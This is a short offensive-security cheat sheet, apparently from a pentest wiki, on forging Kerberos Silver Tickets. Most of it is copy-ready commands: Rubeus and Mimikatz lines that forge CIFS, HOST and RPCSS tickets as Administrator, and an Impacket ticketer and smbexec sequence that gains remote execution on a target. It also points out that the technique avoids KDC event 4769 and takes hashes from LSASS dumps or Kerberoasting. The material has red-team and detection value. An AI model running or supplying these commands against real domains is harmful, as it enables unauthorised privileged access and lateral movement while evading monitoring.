# Silver Ticket

Forge a service ticket (TGS) offline using the **target service or computer account's** NT hash or AES-256 key. Because the TGS is sent directly to the target host, **no KDC traffic (`4769`) is generated**.

---

## Prerequisites
- Target computer/service account AES-256 key or NT hash (e.g., from LSASS dump or Kerberoasting crack).
- `<DOMAIN_SID>`.

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
# HTTP / CIFS Silver Ticket
Rubeus.exe silver /service:cifs/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt

# WMI requires BOTH host and rpcss Silver Tickets!
Rubeus.exe silver /service:host/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt
Rubeus.exe silver /service:rpcss/<TARGET> /aes256:<SERVICE_AES256> /sid:<DOMAIN_SID> /user:Administrator /domain:<DOMAIN> /ptt
```
```text
# Mimikatz
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<DOMAIN_SID> /target:<TARGET> /service:cifs /aes256:<SERVICE_AES256> /ptt
```
{% endtab %}
{% tab title="Linux (Impacket ticketer)" %}
```bash
impacket-ticketer -spn cifs/<TARGET> -aesKey <SERVICE_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-smbexec <DOMAIN>/Administrator@<TARGET> -k -no-pass
```
{% endtab %}
{% endtabs %}

{% hint style="info" %}
**Common SPNs:** `cifs/` (SMB/PsExec), `http/` (WinRM), `host/` + `rpcss/` (WMI), `ldap/` (DCSync if targeting DC), `MSSQLSvc/` (SQL).
{% endhint %}

